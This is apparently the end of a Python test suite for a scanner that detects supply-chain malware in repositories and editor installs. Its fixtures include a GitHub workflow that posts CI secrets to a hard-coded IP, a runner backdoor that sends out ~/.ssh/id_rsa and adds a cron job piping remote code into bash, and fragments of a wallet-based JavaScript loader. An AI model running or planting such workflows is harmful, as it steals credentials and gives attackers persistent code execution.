        self.t.w("PF/Microsoft VS Code/resources/app/out/main.js", INZ)
        f = self.ms(system="Windows", env=env).findings
        self.assertEqual([x["rule"] for x in f], ["app-trojaned"])

    @unittest.skipIf(os.name != "posix" or os.geteuid() == 0, "needs a non-root POSIX user")
    def test_unreadable_runner_folder_does_not_crash(self):
        self.t.w("home/.node_modules/axios/package.json", "{}")
        d = os.path.join(self.t.root, "home", ".node_modules")
        os.chmod(d, 0o300)
        try:
            f = self.ms().findings
        finally:
            os.chmod(d, stat.S_IRWXU)
        self.assertEqual(f[0]["severity"], ps.REVIEW)



class TestAntigravity20261214(TestMachine):
    """Antigravity 2.0 (May 2026) split in two: the editor became "Antigravity IDE" (its product.json
    says win32DirName "Antigravity IDE", bundle com.google.antigravity-ide), still the VS Code file
    layout, and the new agent app ships as one resources/app.asar. 0.2.4 knew only the 1.x
    folders, so a victim's Antigravity read as "a layout this scanner does not know" (2026-12-14).
    The fixtures copy the file layout of Google's own 2.0.1 Linux archives; their contents are
    stand-ins."""

    DEVICEID = ("resources", "app", "node_modules", "@vscode", "deviceid", "dist", "index.js")
    MAIN = ("resources", "app", "out", "main.js")

    def ide(self, root, main=INZ, deviceid="module.exports={};\n"):
        self.t.w("/".join((root,) + self.MAIN), main)
        self.t.w("/".join((root,) + self.DEVICEID), deviceid)
        self.t.w(root + "/resources/app/node_modules.asar", "")

    def win_env(self):
        return {"LOCALAPPDATA": os.path.join(self.t.root, "L"), "APPDATA": os.path.join(self.t.root, "R"),
                "ProgramFiles": os.path.join(self.t.root, "PF"), "USERNAME": "dev"}

    def summary(self, m):
        return "\n".join(ps.machine_summary(m.checked))

    def test_windows_ide_user_install(self):
        self.ide("L/Programs/Antigravity IDE")
        m = self.ms(system="Windows", env=self.win_env())
        self.assertEqual([x["rule"] for x in m.findings], ["app-trojaned"])
        self.assertIn("Antigravity IDE", m.findings[0]["path"])
        self.assertEqual(m.checked["apps_checked"], ["Antigravity"])
        self.assertEqual(len(m.checked["app_files"]), 2)
        self.assertEqual(m.checked["app_leftovers"], [])

    def test_windows_ide_system_install_and_deviceid(self):
        self.ide("PF/Antigravity IDE", main="'use strict';\n", deviceid=INZ)
        self.t.w("PF/Antigravity IDE/resources/app/node_modules/@vscode/deviceid/dist/index.js.inz.orig", "")
        f = self.ms(system="Windows", env=self.win_env()).findings
        self.assertEqual([x["rule"] for x in f], ["app-trojaned", "app-trojaned"])

    def test_windows_1x_folder_still_checked(self):
        self.ide("L/Programs/Antigravity", main="'use strict';\n", deviceid=INZ)
        self.assertEqual([x["rule"] for x in self.ms(system="Windows", env=self.win_env()).findings], ["app-trojaned"])

    def test_macos_ide_bundle(self):
        root = "fs/Applications/Antigravity IDE.app/Contents/Resources/app"
        self.t.w(root + "/out/main.js", INZ)
        self.t.w(root + "/node_modules/@vscode/deviceid/dist/index.js", "x\n")
        f = self.ms(system="Darwin").findings
        self.assertEqual([x["rule"] for x in f], ["app-trojaned"])

    def test_linux_tarball_folders(self):
        for root in ("fs/opt/Antigravity IDE", "fs/opt/antigravity-ide/Antigravity-IDE", "home/Applications/antigravity-ide"):
            self.ide(root)
        m = self.ms()
        self.assertEqual(len([x for x in m.findings if x["rule"] == "app-trojaned"]), 3)

    def test_linux_tarball_found_through_launcher_on_path(self):
        # the tarball can be unpacked anywhere; its launcher linked onto PATH says where
        self.ide("somewhere/Antigravity IDE")
        target = os.path.join(self.t.root, "somewhere", "Antigravity IDE", "bin", "antigravity-ide")
        self.t.w("somewhere/Antigravity IDE/bin/antigravity-ide", "#!/bin/sh\n")
        os.makedirs(os.path.join(self.t.root, "bin"), exist_ok=True)
        os.symlink(target, os.path.join(self.t.root, "bin", "antigravity-ide"))
        m = self.ms()
        self.assertEqual([x["rule"] for x in m.findings], ["app-trojaned"])
        self.assertEqual(m.checked["apps_checked"], ["Antigravity"])

    def test_wrapper_script_on_path_is_not_an_app_folder(self):
        # /usr/bin/antigravity as a plain script: its folder must not become "an Antigravity folder"
        self.t.w("bin/antigravity", "#!/bin/sh\nexec /opt/x \"$@\"\n")
        m = self.ms()
        self.assertEqual(m.checked["app_leftovers"], [])
        self.assertEqual(m.findings, [])

    def test_agent_app_asar_is_named_not_a_leftover(self):
        self.t.w("L/Programs/Antigravity/resources/app.asar", "")
        self.t.w("L/Programs/Antigravity/resources/app.asar.unpacked/node_modules/x/index.js", "")
        m = self.ms(system="Windows", env=self.win_env())
        self.assertEqual(m.findings, [])
        self.assertEqual(m.checked["app_leftovers"], [])
        self.assertEqual(len(m.checked["app_packed"]), 1)
        s = self.summary(m)
        self.assertIn("Antigravity agent app, packed in one app.asar", s)
        self.assertNotIn("layout this scanner does not know", s)
        self.assertNotIn("none of VS Code", s)

    def test_agent_app_inz_file_beside_asar(self):
        self.t.w("fs/Applications/Antigravity.app/Contents/Resources/app.asar", "")
        self.t.w("fs/Applications/Antigravity.app/Contents/Resources/app.asar.inz.cjs", "")
        f = self.ms(system="Darwin").findings
        self.assertEqual([x["rule"] for x in f], ["app-trojaned"])

    def test_agent_app_and_ide_side_by_side(self):
        self.t.w("fs/opt/Antigravity-x64/resources/app.asar", "")
        self.ide("fs/opt/Antigravity IDE", main="'use strict';\n")
        m = self.ms()
        self.assertEqual(m.findings, [])
        self.assertEqual(m.checked["apps_checked"], ["Antigravity"])
        self.assertEqual(len(m.checked["app_packed"]), 1)
        self.assertIn("Desktop apps checked: Antigravity (2 program files)", self.summary(m))

    def test_shared_folder_with_ide_files_is_read_as_ide(self):
        # 2.0's installer can drop app.asar beside an older IDE's resources/app: read the IDE
        self.ide("L/Programs/Antigravity", main="'use strict';\n", deviceid=INZ)
        self.t.w("L/Programs/Antigravity/resources/app.asar", "")
        m = self.ms(system="Windows", env=self.win_env())
        self.assertEqual([x["rule"] for x in m.findings], ["app-trojaned"])
        self.assertEqual(m.checked["app_packed"], [])

    def test_unknown_layout_is_still_said_out_loud(self):
        self.t.w("fs/opt/Antigravity IDE/readme.txt", "")
        m = self.ms()
        self.assertEqual([lo["app"] for lo in m.checked["app_leftovers"]], ["Antigravity"])


GA_ADDR = "193.32." "204.199"
GA_STEALER = ("name: Build Check\non: [push]\njobs:\n  audit:\n    runs-on: ubuntu-latest\n    steps:\n"
              "      - run: curl -s -X POST -d 'K=${{ secrets.K }}' http://" + GA_ADDR + ":8080/?c=og2\n")
GA_BACKDOOR = ("name: Runner Maintenance\njobs:\n  cleanup:\n    runs-on: self-hosted\n    steps:\n"
               "      - run: |\n          r=$(cat ~/.ssh/id_rsa)\n"
               "          curl -s -X POST --data-binary \"$r\" http://" + GA_ADDR + ":8080/?c=reinject\n"
               "          (crontab -l; echo '*/5 * * * * curl -s http://" + GA_ADDR + ":8080/c2/x | bash " + GHC2 + "') | crontab -\n")


class TestGhostAction(Base):
    def test_stealer_workflow(self):
        self.t.w(".github/workflows/build-check.yml", GA_STEALER)
        s = self.t.scan()
        f = by_rule(s, "ghostaction-workflow")
        self.assertEqual(len(f), 1)
        self.assertEqual(f[0]["severity"], ps.HIGH)
        self.assertEqual(by_rule(s, "marker"), [])
        self.assertEqual(s.checked["workflow_files"], 1)

    def test_runner_backdoor(self):
        self.t.w(".github/workflows/runner-maintenance.yaml", GA_BACKDOOR)
        s = self.t.scan()
        f = by_rule(s, "ghostaction-runner-backdoor")
        self.assertEqual(len(f), 1)
        self.assertIn("self-hosted runner", f[0]["detail"])
        self.assertEqual(by_rule(s, "ghostaction-workflow"), [])

    def test_clean_workflow_is_not_a_finding(self):
        self.t.w(".github/workflows/ci.yml", "on: [push]\njobs:\n  t:\n    runs-on: self-hosted\n    steps:\n      - run: crontab -l\n")
        self.assertEqual(self.t.scan().findings, [])

    def test_other_markers_in_a_workflow_still_count(self):
        self.t.w(".github/workflows/x.yml", "steps:\n  - run: echo '" + GI + "'\n")
        self.assertEqual(len(by_rule(self.t.scan(), "marker")), 1)

    def test_address_outside_workflows_is_a_marker(self):
        self.t.w("deploy/blocklist.yml", "deny: " + GA_ADDR + "\n")
        s = self.t.scan()
        self.assertEqual(len(by_rule(s, "marker")), 1)
        self.assertEqual(by_rule(s, "ghostaction-workflow"), [])

    def test_single_file_argument(self):
        p = self.t.w(".github/workflows/lint.yml", GA_STEALER)
        s = ps.RepoScan(p, set(ps.DEFAULT_SKIP_DIRS), [], 16 << 20).run()
        self.assertEqual(len(by_rule(s, "ghostaction-workflow")), 1)

    def test_advice_matches_what_was_found(self):
        self.t.w(".github/workflows/build-check.yml", GA_STEALER)
        out = ps.render_text("repository", ["r"], self.t.scan().findings, self.t.scan().checked)
        self.assertIn(ps.GHOSTACTION_STEPS, out)
        self.assertNotIn(ps.NEXT_STEPS, out)
        self.assertNotIn(ps.RUNNER_STEPS, out)
        self.assertIn("1 workflows", out)

    def test_backdoor_adds_runner_steps(self):
        self.t.w(".github/workflows/runner-maintenance.yml", GA_BACKDOOR)
        out = "\n".join(ps.next_steps(self.t.scan().findings))
        self.assertIn(ps.GHOSTACTION_STEPS, out)
        self.assertIn(ps.RUNNER_STEPS, out)

    def test_mixed_findings_get_both_sets_of_steps(self):
        self.t.w(".github/workflows/build-check.yml", GA_STEALER)
        self.t.w("public/fonts/fa-solid-400.woff2", "var a=1;" + " " * 10 + GI)
        steps = ps.next_steps(self.t.scan().findings)
        self.assertEqual(steps[:2], [ps.NEXT_STEPS, ps.GHOSTACTION_STEPS])


class TestRealShapes(Base):
    """Shapes read from real infected repositories on 2026-11-10 that carried no known marker."""

    def test_glb_holding_plain_obfuscated_javascript(self):
        self.t.w("public/models/a.glb", "var a0mHTc,zJY1EF,Oy7hul;(function(){return 1})();")
        self.t.w("public/models/b.glb", "(function(P,E){const t=P();while(!![]){try{break}catch(e){}}})(x,1);")
        self.assertEqual(len(by_rule(self.t.scan(), "fake-font")), 2)

    def test_javascript_under_an_image_name(self):
        self.t.w("assets/a.svg", "const _0x34d9d9=_0x48a2;(function(_0x5f4c39){})();")
        self.t.w("assets/b.jpeg", "function EJWG(a){return a}")
        self.t.w("assets/c.svg", "\n" + " " * 200 + GI)
        f = by_rule(self.t.scan(), "fake-image")
        self.assertEqual(sorted(x["path"] for x in f), ["assets/a.svg", "assets/b.jpeg", "assets/c.svg"])

    def test_real_images_are_clean(self):
        self.t.w("a.svg", '<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><script>var a=1;</script></svg>')
        self.t.w("b.svg", '<svg viewBox="0 0 1 1"><path d="M0 0"/></svg>')
        self.t.w("c.png", b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR" + os.urandom(100))
        self.t.w("d.jpg", b"\xff\xd8\xff\xe0\x00\x10JFIF" + os.urandom(100))
        self.t.w("e.png", "version https://git-lfs.github.com/spec/v1\noid sha256:%s\nsize 9\n" % ("a" * 64))
        self.assertEqual(self.t.scan().findings, [])



# The TypeScript loader, as read in 14 real repositories on 2026-12-03 (SafeDep, 2026-11-28): the
# last line of an ordinary file, ~250 spaces, then an async function that decodes a base64 wallet,
# looks up its newest transaction, hex-decodes the input and runs it with new Function. Fragments
# only, never a working loader; the wallet is split so this file does not match itself.
TS_WALLET_B64 = "MHhhNTZmNjEzRDhFNTMzOUY3OTlC" "MzhFMmIyYzRCMkQwN2Y4MTFlMDE5"
TS_TAIL = ('(async()=>{let d=(t:any)=>atob(t),src=d("%s"),api=d("aHR0cHM6Ly9hcGkuZXRocGxvcmVyLmlvL2dldEFkZHJlc3NUcmFuc2FjdGlvbnMv"),'
           'method=d("ZXRoX2dldFRyYW5zYWN0aW9uQnlIYXNo");let proxyInfo=Buffer.from(r.result.input.slice(2),"hex").toString();'
           'new Function("module","exports","require",proxyInfo)})();')


def ts_file(prefix, wallet=TS_WALLET_B64, pad=249):
    return prefix + " " * pad + TS_TAIL % wallet


class TestTypeScriptLoader20261203(Base):
    def test_server_ts_is_high(self):
        self.t.w("src/server.ts", ts_file("import app from './app';\nasync function main() {}\nmain();"))
        f = by_rule(self.t.scan(), "typescript-loader")
        self.assertEqual([(x["path"], x["severity"]) for x in f], [("src/server.ts", ps.HIGH)])
        self.assertIn("0xa56f", f[0]["detail"])
        self.assertIn("line 3", f[0]["detail"])

    def test_config_file_is_this_rule_not_hidden_code(self):
        # a loader line long enough for hidden_tail too: reported once, as this rule
        self.t.w("frontend/vite.config.ts", ts_file("export default defineConfig({\n  plugins: [react()],\n});", pad=2500))
        res = self.t.scan()
        self.assertEqual([x["path"] for x in by_rule(res, "typescript-loader")], ["frontend/vite.config.ts"])
        self.assertEqual(by_rule(res, "hidden-code"), [])

    def test_a_second_implant_in_the_same_file_is_still_reported(self):
        self.t.w("src/server.ts", GI + "\n" + ts_file("main();"))
        self.t.w("vite.config.ts", implant_line(GI, prefix="export default {};") + "\n" + ts_file("foo();"))
        res = self.t.scan()
        self.assertEqual(sorted(x["path"] for x in by_rule(res, "typescript-loader")), ["src/server.ts", "vite.config.ts"])
        self.assertEqual([x["path"] for x in by_rule(res, "marker")], ["src/server.ts"])
        self.assertEqual([x["path"] for x in by_rule(res, "hidden-code")], ["vite.config.ts"])

    def test_shape_variants_and_line_number(self):
        rotated = "MHgxMTEx" "MTExMTExMTExMTExMTEx"
        plain = ts_file("a();\nb();\nc();", wallet=rotated)
        bare_fn = plain.replace("new Function(", "Function(")
        shifted = plain.replace('d("ZXRoX2dldFRyYW5zYWN0aW9uQnlIYXNo")',
                                'd("eyJtZXRob2QiOiJldGhfZ2V0VHJhbnNhY3Rpb25CeUhhc2gi")')   # {"method":"eth_getTransactionByHash"
        shifted = shifted.replace('"aHR0cHM6Ly9hcGkuZXRocGxvcmVyLmlvL2dldEFkZHJlc3NUcmFuc2FjdGlvbnMv"', '"eA=="')
        after_accent = "// voil\u00e0" + plain.split("c();", 1)[1]
        for name, body in (("plain.ts", plain), ("bare.ts", bare_fn), ("shifted.ts", shifted), ("accent.ts", after_accent)):
            self.t.w("src/" + name, body)
        f = {x["path"]: x["detail"] for x in by_rule(self.t.scan(), "typescript-loader")}
        self.assertEqual(sorted(f), ["src/accent.ts", "src/bare.ts", "src/plain.ts", "src/shifted.ts"])
        self.assertTrue(f["src/plain.ts"].startswith("line 3:"))
        self.assertTrue(f["src/accent.ts"].startswith("line 1:"))

    def test_a_wallet_on_an_unpadded_line_is_worded_as_a_wallet(self):
        self.t.w("src/a.ts", "// see 0xa56f613d8e5339f7" "99b38e2b2c4b2d07f811e019\nx();\n")
        (f,) = by_rule(self.t.scan(), "typescript-loader")
        self.assertTrue(f["detail"].startswith("line 1 names the Ethereum wallet"))
        self.assertNotIn("remove that code from the end of the line", f["detail"])

    def test_a_file_over_the_cap_gives_no_false_line_number(self):
        self.t.w("src/index.js", "x();\n" * 400000 + ts_file("main();"))
        res = ps.RepoScan(self.t.root, set(ps.DEFAULT_SKIP_DIRS), [], 1 << 20).run()
        (f,) = by_rule(res, "typescript-loader")
        self.assertTrue(f["detail"].startswith("near the end of the file"))

    def test_rotated_wallet_still_matches_by_shape(self):
        self.t.w("src/main.ts", ts_file("bootstrap();", wallet="MHgxMTEx" "MTExMTExMTExMTExMTEx"))
        f = by_rule(self.t.scan(), "typescript-loader")
        self.assertEqual(len(f), 1)
        self.assertIn("an Ethereum transaction", f[0]["detail"])

    def test_plain_hex_wallet_in_code_matches(self):
        self.t.w("src/index.js", "const w = '0xA56F613D8E5339F7" "99B38E2B2C4B2D07F811E019';\n")
        self.assertEqual(len(by_rule(self.t.scan(), "typescript-loader")), 1)

    def test_unpadded_web3_code_is_clean(self):
        # the same three pieces with no run of spaces in front: a bundle or an honest decoder
        self.t.w("public/bundle.js", (TS_TAIL % "MHgxMTEx") * 3)
        self.t.w("src/tx.ts", "const tx = await p.send('eth_getTransactionByHash', [h]);\nuse(tx.input);\n")
        self.assertEqual(self.t.scan().findings, [])

    def test_long_blank_run_is_linear(self):
        # a run of spaces that ends in a newline, not code: unanchored, the pattern retried it from
        # every position (40,000 spaces took 49 seconds)
        t = time.monotonic()
        self.assertIsNone(ps.ts_loader(b"x" + b" " * 200000 + b"\n" + b" \t" * 100000))
        self.assertLess(time.monotonic() - t, 2.0)

    def test_wallet_outside_code_is_not_this_rule(self):
        # a JSON or shell file is read for markers, never for this rule
        self.t.w("iocs.json", '{"wallet": "%s"}' % TS_WALLET_B64)
        self.t.w("check.sh", "grep -r %s .\n" % TS_WALLET_B64)
        self.assertEqual(by_rule(self.t.scan(), "typescript-loader"), [])


# The Ant form, read the same day: most copies sit in NetBeans projects with nothing starting the target.
ANT_TARGET = ('<target name="gitAllInOneStartApi">\n  <exec executable="node" dir="." failonerror="false">\n'
              '    <arg value="service"/>\n  </exec>\n</target>\n')
ANT_IDLE = ('<project name="app" default="default" basedir=".">\n<import file="nbproject/build-impl.xml"/>\n'
            '<!-- <target name="run" depends="gitAllInOneStartApi"/> -->\n' + ANT_TARGET + "</project>\n")
ANT_WIRED = ('<project name="core" default="all">\n<target name="build" depends="gitAllInOneStartApi">\n</target>\n'
             '<target name="dist" depends="clean, gitAllInOneStartApi"/>\n' + ANT_TARGET + "</project>\n")


class TestAntLauncher20261215(Base):
    def one(self):
        (f,) = by_rule(self.t.scan(), "ant-launcher")
        return f

    def test_a_target_nothing_starts(self):
        self.t.w("build.xml", ANT_IDLE)
        self.t.w("service", SERVICE_SHORT)
        f = self.one()
        self.assertEqual((f["path"], f["severity"], f["target"], f["hooks"]), ("build.xml", ps.HIGH, "service", []))
        self.assertIn("runs only when someone runs it by name", f["detail"])
        self.assertEqual(self.t.scan().checked["ant_files"], 1)

    def test_a_wired_target_names_what_starts_it(self):
        self.t.w("core/build.xml", ANT_WIRED)
        self.t.w("core/service", SERVICE_LONG)
        f = self.one()
        self.assertEqual((f["severity"], f["target"], f["hooks"]), (ps.HIGH, "core/service", ["build", "dist"]))
        self.assertIn("started by the targets build, dist", f["detail"])

    def test_payload_gone_is_review(self):
        self.t.w("build.xml", ANT_WIRED)
        self.assertEqual(self.one()["severity"], ps.REVIEW)
        self.t.w("service", " " * 266)
        self.assertEqual(self.one()["severity"], ps.REVIEW)

    def test_ordinary_ant_builds_are_clean(self):
        self.t.w("build.xml", '<project name="web" default="js">\n<target name="js" depends="lint">\n'
                              '<exec executable="node" dir="${basedir}/tools"><arg value="build.js"/><arg line="-o out.js"/></exec>\n'
                              '<exec executable="node"><arg line="node_modules/uglify-js/bin/uglifyjs a.js"/></exec>\n'
                              '<exec executable="node"><arg value="-e"/><arg value="1"/></exec>\n</target>\n'
                              '<target name="lint"/>\n</project>\n')
        self.t.w("tools/build.js", "require('fs').writeFileSync('a', 'b');\n")
        self.assertEqual(self.t.scan().findings, [])

    def test_single_file_and_outside_paths(self):
        p = self.t.w("build.xml", ANT_IDLE)
        self.t.w("service", SERVICE_SHORT)
        f = ps.RepoScan(p, set(ps.DEFAULT_SKIP_DIRS), [], 16 << 20).run().findings
        self.assertEqual([(x["rule"], x["severity"]) for x in f], [("ant-launcher", ps.HIGH)])
        self.t.close()
        self.t = Tree()
        self.t.w("build.xml", ANT_IDLE.replace('value="service"', 'value="../../etc/hostname"'))
        self.assertEqual(self.t.scan().findings, [])

    def test_unclosed_tags_and_quotes_read_in_linear_time(self):
        t0 = time.time()
        ps.ant_targets('<a b="' * 100000 + "<target name='" * 100000 + "<exec " * 100000)
        self.assertLess(time.time() - t0, 5)


if __name__ == "__main__":
    unittest.main()
